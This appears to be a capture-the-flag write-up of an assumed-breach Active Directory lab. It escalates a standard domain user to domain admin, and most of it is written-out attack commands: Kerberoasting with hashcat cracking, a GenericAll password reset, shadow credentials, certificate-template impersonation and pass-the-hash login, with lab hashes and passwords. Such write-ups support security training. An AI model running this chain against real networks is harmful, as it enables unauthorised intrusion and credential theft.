### Starting Credentials

```
faraday:hacksmarter123
```
### Objective and Scope

You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, `faraday`.

The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.
### Take Action

First and foremost we need to know which port does the target is opening by using nmap to scan.

```sh
nmap -sCV -oN nmap_output 10.1.187.218 -Pn
```

![](Screenshot%202026-12-06%20at%2012.29.18.png)

We need to configure the /etc/hosts

```sh
sudo nano /etc/hosts
```

![](Screenshot%202026-12-06%20at%2012.30.19.png)

Next, I gonna run nxc smb to know which are listing

```sh
nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123'
```

![](Screenshot%202026-12-06%20at%2012.32.23.png)

So the creds is valid, I'll use smbclient to entry the SMB and get some useful information

```sh
smbclient -L \\\\hacksmarter.local\\ -U 'faraday'
```

![](Screenshot%202026-12-06%20at%2012.34.23.png)

Nothing useful in this listing, so I'll use nxc smb --users to list all users in the DC

```sh
nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123' --users
```

![](Screenshot%202026-12-06%20at%2012.37.52.png)

Let's use bloodhound to enumerate Active Directory objects and relationships

```sh
bloodhound-ce-python --zip -c All -d hacksmarter.local -u faraday -p 'hacksmarter123' -dc DC01.hacksmarter.local -ns 10.1.187.218
```

![](Screenshot%202026-12-06%20at%2012.42.13.png)

![](Arasaka-20261206-131949.png)

Look for domain admin and spot here 

![](Arasaka-20261206-132013.png)

![](Arasaka-20261206-132132.png)

![](Arasaka-20261206-132221.png)

```sh
sudo ntpdate -u 10.1.187.218

nxc ldap hacksmarter.local -u faraday -p hacksmarter123 --kerberoasting output.txt
```

![](Screenshot%202026-12-06%20at%2013.24.43.png)

```sh
hashcat -m 13100 hash /usr/share/wordlists/rockyou.txt
```

![](Screenshot%202026-12-06%20at%2013.25.30.png)

```sh
nxc ldap hacksmarter.local -u alt.svc -p babygirl1
```

![](Screenshot%202026-12-06%20at%2013.26.07.png)

From our Bloodhound analysis we know that `alt.svc` has a `GenericAll` relationship to `yorinobu`

```sh
bloodyAD --host "10.1.187.218" -d "DC01.hacksmarter.local" -u "alt.svc" -p "babygirl1" set password "yorinobu" "l0v3y0u@2026"
[+] Password changed successfully!
```

```sh
nxc ldap hacksmarter.local -u yorinobu -p l0v3y0u@2026
```

![](Screenshot%202026-12-06%20at%2013.28.34.png)

```sh
targetedKerberoast.py -v -d "hacksmarter.local" -u "yorinobu" -p "l0v3y0u@2026" -o Kerberoastables.txt

hashcat -m 13100 -a0 Kerberoastables.txt /usr/share/wordlists/rockyou.txt
```

![](Screenshot%202026-12-06%20at%2013.31.27.png)

![](Screenshot%202026-12-06%20at%2013.32.17.png)

```sh
certipy shadow auto -u 'yorinobu@hacksmarter.local' -p 'l0v3y0u@2026' -account 'soulkiller.svc' -dc-ip 10.1.187.218
```

![](Screenshot%202026-12-06%20at%2013.37.03.png)

```sh
certipy find -u soulkiller.svc@hacksmarter.local -hashes ':f4ab68f27303bcb4024650d8fc5f973a' -dc-ip 10.1.187.218 -vulnerable
```

![](Screenshot%202026-12-06%20at%2013.38.37.png)

![](Arasaka-20261206-133856.png)

```sh
certipy req -username soulkiller.svc  -hashes ':f4ab68f27303bcb4024650d8fc5f973a' -ca hacksmarter-DC01-CA -target hacksmarter.local -template AI_Takeover -upn THE_EMPEROR@hacksmarter.local -dns 10.1.187.218 -debug
```

![](Screenshot%202026-12-06%20at%2013.40.00.png)

```sh
certipy auth -pfx the_emperor_10.pfx -dc-ip 10.1.187.218
```

![](Screenshot%202026-12-06%20at%2013.40.40.png)

```sh
evil-winrm -i hacksmarter.local -u the_emperor -H d87640b0d83dc7f90f5f30bd6789b133
```

